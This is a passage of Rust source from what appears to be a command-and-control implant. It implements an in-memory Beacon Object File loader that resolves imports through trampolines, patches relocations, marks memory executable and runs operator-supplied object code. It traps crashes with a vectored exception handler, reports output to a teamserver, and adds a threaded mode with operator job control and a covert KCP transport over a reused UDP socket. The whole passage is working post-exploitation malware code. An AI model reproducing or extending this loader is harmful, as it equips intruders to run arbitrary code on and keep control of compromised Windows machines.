                    missing_symbols.push(sym_name.clone());
                }
            }
        } else if let Some(addr) = resolve_direct_runtime_symbol(sym_name) {
            // 直接调用形态（`call rel32`）：不能把 ntdll 的高地址写进位移，
            // 改指向紧贴 BOF 的跳板；跳板只是 `jmp [rip]`，调用语义不变。
            match near_alloc(
                image_base,
                &anchor_bases,
                &mut near_pages,
                &mut near_cursor,
                THUNK_SIZE,
            ) {
                Some(thunk) => {
                    write_thunk(thunk, addr);
                    resolved_imports.insert(sym_idx_key, thunk);
                }
                None => missing_symbols.push(sym_name.clone()),
            }
        } else {
            // 未知的裸外部符号：记进缺失清单，由下面的统一失败路径处理。
            missing_symbols.push(sym_name.clone());
        }
    }

    // Report missing symbols
    if !missing_symbols.is_empty() {
        let mut callbacks = Vec::new();
        for sym in &missing_symbols {
            let mut payload = Vec::new();
            let sym_bytes = sym.as_bytes();
            payload.extend_from_slice(&(sym_bytes.len() as u32).to_le_bytes());
            tracing::info!(
                resolved = resolved_imports.len(),
                missing = missing_symbols.len(),
                "BOF: import resolution complete"
            );
            payload.extend_from_slice(sym_bytes);
            callbacks.push(BofCallback {
                callback_type: BOF_SYMBOL_NOT_FOUND,
                payload,
                request_id: 0,
            });
        }
        callbacks.push(BofCallback {
            callback_type: BOF_COULD_NOT_RUN,
            payload: Vec::new(),
            request_id: 0,
        });

        // Cleanup
        if !section_region.is_null() {
            unsafe {
                windows_sys::Win32::System::Memory::VirtualFree(
                    section_region.cast(),
                    0,
                    windows_sys::Win32::System::Memory::MEM_RELEASE,
                );
            }
        }
        for &page in &near_pages {
            unsafe {
                windows_sys::Win32::System::Memory::VirtualFree(
                    page.cast(),
                    0,
                    windows_sys::Win32::System::Memory::MEM_RELEASE,
                );
            }
        }

        return BofResult { callbacks };
    }
    let imports_done = started.elapsed();

    // ── Apply relocations ───────────────────────────────────────────────

    tracing::info!("BOF: applying relocations");
    for (sec_idx, sec) in sections.iter().enumerate() {
        if sec.number_of_relocations == 0 || section_bases[sec_idx].is_null() {
            continue;
        }

        let reloc_offset = sec.pointer_to_relocations as usize;
        for r in 0..sec.number_of_relocations as usize {
            let roff = reloc_offset + r * 10; // each relocation entry is 10 bytes
            if roff + 10 > object_data.len() {
                break;
            }

            let reloc = CoffRelocation {
                virtual_address: read_u32_le(object_data, roff),
                symbol_table_index: read_u32_le(object_data, roff + 4),
                reloc_type: read_u16_le(object_data, roff + 8),
            };

            let sym_index = reloc.symbol_table_index as usize;
            let target_addr = if let Some(&imp_addr) = resolved_imports.get(&sym_index) {
                imp_addr
            } else if external_symbols.contains_key(&sym_index) {
                // 外部符号没解析出地址时 symbol_values 里是 0。把 0 补进
                // `call rel32` 会让执行流跳到「rip 高位 + 0」的垃圾页，比直接
                // 失败危险得多：这里跳过，让 BOF 走 missing symbol 失败路径。
                warn!(
                    symbol_index = sym_index,
                    "BOF: relocation references unresolved external symbol, skipped"
                );
                continue;
            } else if sym_index < symbol_values.len() {
                symbol_values[sym_index]
            } else {
                continue;
            };

            let patch_addr = unsafe { section_bases[sec_idx].add(reloc.virtual_address as usize) };

            match reloc.reloc_type {
                IMAGE_REL_AMD64_REL32 => {
                    // RIP-relative 32-bit displacement.
                    //
                    // IMPORTANT: the existing 4-byte value at the patch site is
                    // an addend left by the compiler — typically the offset of a
                    // variable within its section (e.g. `.data+0x10` to reach
                    // the `output` global).  When the relocation references a
                    // section symbol (value=0), this addend is the ONLY thing
                    // identifying the specific variable.  We must ADD it to our
                    // computed delta, not overwrite it.  For import/external
                    // symbols the addend is 0, so this is always safe.
                    let rip = patch_addr as u64 + 4; // next instruction
                    let addend = unsafe { ptr_read_i32(patch_addr) } as u64;
                    let delta = target_addr.wrapping_add(addend).wrapping_sub(rip) as i32;
                    unsafe {
                        std::ptr::copy_nonoverlapping(delta.to_le_bytes().as_ptr(), patch_addr, 4);
                    }
                }
                IMAGE_REL_AMD64_ADDR64 => unsafe {
                    std::ptr::copy_nonoverlapping(
                        target_addr.to_le_bytes().as_ptr(),
                        patch_addr,
                        8,
                    );
                },
                IMAGE_REL_AMD64_ADDR32NB => {
                    // image-relative：写的是相对 __ImageBase 的 32 位 RVA，不是绝对 VA。
                    // 直接截断绝对地址会得到一个完全不沾边的位移，.pdata 一用就崩。
                    let delta = target_addr.wrapping_sub(image_base) as i32;
                    unsafe {
                        std::ptr::copy_nonoverlapping(delta.to_le_bytes().as_ptr(), patch_addr, 4);
                    }
                }
                _ => {
                    // Also handle REL32_1 through REL32_5 (reloc types 5-9)
                    if reloc.reloc_type >= 5 && reloc.reloc_type <= 9 {
                        let extra = (reloc.reloc_type - 4) as u64;
                        let rip = patch_addr as u64 + 4 + extra;
                        let addend = unsafe { ptr_read_i32(patch_addr) } as u64;
                        let delta = target_addr.wrapping_add(addend).wrapping_sub(rip) as i32;
                        unsafe {
                            std::ptr::copy_nonoverlapping(
                                delta.to_le_bytes().as_ptr(),
                                patch_addr,
                                4,
                            );
                        }
                    }
                }
            }
        }
    }

    // ── Set executable memory protections ───────────────────────────────

    for (i, sec) in sections.iter().enumerate() {
        if section_bases[i].is_null() {
            continue;
        }
        let size = std::cmp::max(sec.size_of_raw_data, sec.virtual_size) as usize;
        if size == 0 {
            continue;
        }

        let is_exec = sec.characteristics & (IMAGE_SCN_CNT_CODE | IMAGE_SCN_MEM_EXECUTE) != 0;
        let is_write = sec.characteristics & IMAGE_SCN_MEM_WRITE != 0;

        let prot = match (is_exec, is_write) {
            (true, true) => windows_sys::Win32::System::Memory::PAGE_EXECUTE_READWRITE,
            (true, false) => windows_sys::Win32::System::Memory::PAGE_EXECUTE_READ,
            (false, true) => windows_sys::Win32::System::Memory::PAGE_READWRITE,
            (false, false) => windows_sys::Win32::System::Memory::PAGE_READONLY,
        };

        let mut old_prot: u32 = 0;
        unsafe {
            windows_sys::Win32::System::Memory::VirtualProtect(
                section_bases[i].cast(),
                size,
                prot,
                &mut old_prot,
            );
        }
    }
    // 跳板页收尾：装配期用 RWX 方便连续追加，执行前统一降成 RX（W^X）。
    for &page in &near_pages {
        let mut old_prot: u32 = 0;
        unsafe {
            windows_sys::Win32::System::Memory::VirtualProtect(
                page.cast(),
                NEAR_PAGE_SIZE,
                windows_sys::Win32::System::Memory::PAGE_EXECUTE_READ,
                &mut old_prot,
            );
        }
    }

    tracing::info!(
        entry_found = entry_point.is_some(),
        "BOF: memory protections set, ready to execute"
    );
    let reloc_done = started.elapsed();

    // ── Execute the entry point ─────────────────────────────────────────

    // Install the output buffer into TLS so Beacon API callbacks can
    // append output during execution.
    BOF_OUTPUT_TLS.with(|cell| cell.set(&mut bof_output as *mut Vec<u8>));

    let callbacks = if let Some(ep) = entry_point {
        // BOF entry: void go(char* args, int arg_len)
        type BofEntry = unsafe extern "C" fn(*const u8, u32);
        let func: BofEntry = unsafe { std::mem::transmute(ep) };
        tracing::info!(ep = format!("{:p}", ep), "BOF: calling entry point go()");

        // Install VEH so we can capture the exception code/address if the
        // BOF crashes.  catch_unwind cannot catch Windows hardware exceptions
        // (SEH), so without VEH we lose all diagnostic info on an AV.
        crash_veh::reset();
        let veh_handle = unsafe {
            windows_sys::Win32::System::Diagnostics::Debug::AddVectoredExceptionHandler(
                1, // first handler
                Some(crash_veh::handler),
            )
        };
        if veh_handle.is_null() {
            tracing::warn!("BOF: failed to install VEH - crash diagnostics unavailable");
        }

        // catch_unwind guards against Rust panics; hardware exceptions are
        // captured by the VEH above (it returns CONTINUE_EXECUTION, so the
        // process survives even if the BOF crashes).
        let exec_result = std::panic::catch_unwind(std::panic::AssertUnwindSafe(|| unsafe {
            func(bof_arg_data, bof_arg_len);
        }));

        // Remove VEH now that execution is done.
        if !veh_handle.is_null() {
            unsafe {
                windows_sys::Win32::System::Diagnostics::Debug::RemoveVectoredExceptionHandler(
                    veh_handle,
                );
            }
        }

        // If the VEH recorded a hardware exception, report it with the actual
        // exception code and faulting address — far more useful than the
        // generic C++ exception code below.
        if crash_veh::occurred() {
            let code = crash_veh::EXCEPTION_CODE.load(std::sync::atomic::Ordering::SeqCst);
            let addr = crash_veh::EXCEPTION_ADDR.load(std::sync::atomic::Ordering::SeqCst);
            let op = crash_veh::EXCEPTION_OP.load(std::sync::atomic::Ordering::SeqCst);
            let fault_va = crash_veh::EXCEPTION_FAULT_VA.load(std::sync::atomic::Ordering::SeqCst);
            tracing::error!(
                code = format!("0x{:08X}", code as u32),
                addr = format!("0x{:016X}", addr),
                op = if op == 0 {
                    "read"
                } else if op == 1 {
                    "write"
                } else if op == 8 {
                    "execute"
                } else {
                    "?"
                },
                fault_va = format!("0x{:016X}", fault_va),
                "BOF: VEH captured exception during execution"
            );
            // Return a BOF_EXCEPTION callback with the real exception code.
            vec![BofCallback {
                callback_type: BOF_EXCEPTION,
                payload: {
                    let mut p = Vec::new();
                    p.extend_from_slice(&(code as u32).to_le_bytes());
                    p.extend_from_slice(&addr.to_le_bytes());
                    p.extend_from_slice(&op.to_le_bytes());
                    p.extend_from_slice(&fault_va.to_le_bytes());
                    p
                },
                request_id: 0,
            }]
        } else {
            match exec_result {
                Ok(()) => {
                    tracing::info!(output_len = bof_output.len(), "BOF: execution completed");
                    let mut cbs = Vec::new();
                    // If there's captured output, send it
                    if !bof_output.is_empty() {
                        let mut payload = Vec::new();
                        payload.extend_from_slice(&(bof_output.len() as u32).to_le_bytes());
                        payload.extend_from_slice(&bof_output);
                        cbs.push(BofCallback {
                            callback_type: BOF_CALLBACK_OUTPUT,
                            payload,
                            request_id: 0,
                        });
                    }
                    cbs.push(BofCallback {
                        callback_type: BOF_RAN_OK,
                        payload: Vec::new(),
                        request_id: 0,
                    });
                    cbs
                }
                Err(_) => {
                    vec![BofCallback {
                        callback_type: BOF_EXCEPTION,
                        payload: {
                            let mut p = Vec::new();
                            p.extend_from_slice(&0xE06D7363u32.to_le_bytes()); // C++ exception code
                            p.extend_from_slice(&(ep as u64).to_le_bytes()); // address
                            p
                        },
                        request_id: 0,
                    }]
                }
            }
        }
    } else {
        warn!(function_name, "BOF: entry point not found");
        vec![BofCallback { callback_type: BOF_COULD_NOT_RUN, payload: Vec::new(), request_id: 0 }]
    };

    // ── Cleanup ─────────────────────────────────────────────────────────

    if !section_region.is_null() {
        unsafe {
            windows_sys::Win32::System::Memory::VirtualFree(
                section_region.cast(),
                0,
                windows_sys::Win32::System::Memory::MEM_RELEASE,
            );
        }
    }

    // 跳板与指针槽只在 BOF 执行期间有用，执行结束后随即释放。
    for &page in &near_pages {
        unsafe {
            windows_sys::Win32::System::Memory::VirtualFree(
                page.cast(),
                0,
                windows_sys::Win32::System::Memory::MEM_RELEASE,
            );
        }
    }

    // Clear TLS pointer — the bof_output Vec is about to go out of scope.
    BOF_OUTPUT_TLS.with(|cell| cell.set(std::ptr::null_mut()));

    tracing::debug!(
        symbols_us = u64::try_from(symbols_done.as_micros()).unwrap_or(u64::MAX),
        imports_us = u64::try_from(imports_done.as_micros()).unwrap_or(u64::MAX),
        reloc_us = u64::try_from(reloc_done.as_micros()).unwrap_or(u64::MAX),
        total_us = u64::try_from(started.elapsed().as_micros()).unwrap_or(u64::MAX),
        "BOF: loader phase timings"
    );

    BofResult { callbacks }
}

// ─── Non-Windows stub ───────────────────────────────────────────────────────

/// On non-Windows targets, BOF execution is unsupported.
#[cfg(not(windows))]
pub fn coffee_execute(
    _function_name: &str,
    _object_data: &[u8],
    _arg_data: &[u8],
    _threaded: bool,
) -> BofResult {
    warn!("BOF execution is only supported on Windows");
    BofResult {
        callbacks: vec![BofCallback {
            callback_type: BOF_COULD_NOT_RUN,
            payload: Vec::new(),
            request_id: 0,
        }],
    }
}

// ─── Threaded BOF execution ─────────────────────────────────────────────────

/// Parameters transferred to a BOF thread created by [`coffee_execute_threaded`].
#[cfg(windows)]
struct BofThreadArgs {
    function_name: String,
    object_data: Vec<u8>,
    arg_data: Vec<u8>,
    output_queue: BofOutputQueue,
    request_id: u32,
    /// Spawn/token context to install on the new thread before BOF execution.
    spawn_ctx: BofContext,
    /// 停止标志：与 JobStore 共享同一个 Arc，BOF 调 SlJobStopRequested 轮询。
    stop_flag: Arc<AtomicBool>,
    /// 当前会话的 KCP 传输通道（复用 2590 屏幕 UDP socket）。
    ///
    /// `None` 表示屏幕 UDP 通道未建立，BOF 里的 `SlTransportSend/Recv`
    /// 会直接返回 `-1`，而不是假装发送成功。
    transport: Option<Arc<Mutex<KcpSession>>>,
}

/// Thread entry point for threaded BOF execution.
///
/// # Safety
///
/// `param` must point to a `Box<BofThreadArgs>` that was leaked by
/// [`coffee_execute_threaded`].  Ownership is reclaimed here.
#[cfg(windows)]
#[allow(unsafe_code)]
unsafe extern "system" fn bof_thread_entry(param: *mut std::ffi::c_void) -> u32 {
    // SAFETY: param is a Box<BofThreadArgs> leaked in coffee_execute_threaded.
    let args = unsafe { Box::from_raw(param.cast::<BofThreadArgs>()) };
    // Install spawn context on this thread so Beacon API callbacks
    // (BeaconGetSpawnTo, BeaconSpawnTemporaryProcess) see the configured paths.
    set_bof_context(&args.spawn_ctx);
    set_bof_stop_flag(&args.stop_flag);
    // 分片落点借用线程参数里的队列；线程参数在本函数返回前一直存活。
    let chunk_sink = BofChunkSink { queue: &args.output_queue, request_id: args.request_id };
    set_bof_chunk_sink(&chunk_sink);
    // BOF 线程私有地持有 KCP 会话，供 SlTransportSend/Recv 使用。
    crate::bof_transport::install(args.transport.clone());
    let result = coffee_execute(&args.function_name, &args.object_data, &args.arg_data, false);
    crate::bof_transport::clear();
    clear_bof_chunk_sink();
    clear_bof_stop_flag();
    clear_bof_context();

    // Stamp the originating request ID on every callback so the teamserver can
    // correlate threaded BOF results with the correct task.
    let callbacks: Vec<BofCallback> = result
        .callbacks
        .into_iter()
        .map(|mut cb| {
            cb.request_id = args.request_id;
            cb
        })
        .collect();

    // Forward BOF callbacks to the shared output queue so the main agent loop
    // can drain and send them to the teamserver on the next iteration.
    if let Ok(mut queue) = args.output_queue.lock() {
        queue.extend(callbacks);
    }

    0
}

/// Spawn a BOF in a new Windows thread and return the thread `HANDLE`.
///
/// The returned handle (as `isize`) should be registered in a
/// [`crate::job::JobStore`] so the operator can suspend, resume, or kill the
/// thread via `CommandJob`.  Ownership of the handle is transferred to the
/// caller; close it (or let `JobStore::kill` do so) when the job is done.
///
/// BOF callbacks produced by the thread are pushed into `output_queue` so the
/// main agent loop can drain and forward them to the teamserver.
///
/// Returns `None` if `CreateThread` fails; in that case the argument memory is
/// reclaimed and no thread is started.
#[cfg(windows)]
#[allow(unsafe_code)]
pub fn coffee_execute_threaded(
    function_name: String,
    object_data: Vec<u8>,
    arg_data: Vec<u8>,
    output_queue: BofOutputQueue,
    request_id: u32,
    spawn_ctx: BofContext,
    stop_flag: Arc<AtomicBool>,
    transport: Option<Arc<Mutex<KcpSession>>>,
) -> Option<*mut core::ffi::c_void> {
    let args = Box::new(BofThreadArgs {
        function_name,
        object_data,
        arg_data,
        output_queue,
        request_id,
        spawn_ctx,
        stop_flag,
        transport,
    });
    let param = Box::into_raw(args).cast::<std::ffi::c_void>();

    // SAFETY: param points to a valid Box<BofThreadArgs>; the thread
    // reclaims it via Box::from_raw in bof_thread_entry.
    let handle = unsafe {
        windows_sys::Win32::System::Threading::CreateThread(
            std::ptr::null(),
            0,
            Some(bof_thread_entry),
            param,
            0,
            std::ptr::null_mut(),
        )
    };

    if handle.is_null() {
        // CreateThread failed — reclaim to prevent a memory leak.
        // SAFETY: param still points to our Box<BofThreadArgs>, thread was not started.
        unsafe { drop(Box::from_raw(param.cast::<BofThreadArgs>())) };
        None
    } else {
        Some(handle)
    }
}

/// Non-Windows stub: threaded BOF execution is unsupported.
///
/// Always returns `None`; callers should fall back to synchronous execution.
#[cfg(not(windows))]
pub fn coffee_execute_threaded(
    _function_name: String,
    _object_data: Vec<u8>,
    _arg_data: Vec<u8>,
    _output_queue: BofOutputQueue,
    _request_id: u32,
    _spawn_ctx: BofContext,
    _stop_flag: Arc<AtomicBool>,
    _transport: Option<Arc<Mutex<KcpSession>>>,
) -> Option<*mut core::ffi::c_void> {
    warn!("Threaded BOF execution is only supported on Windows");
    None
}

#[cfg(test)]
#[path = "coffeeldr_tests.rs"]
mod tests;
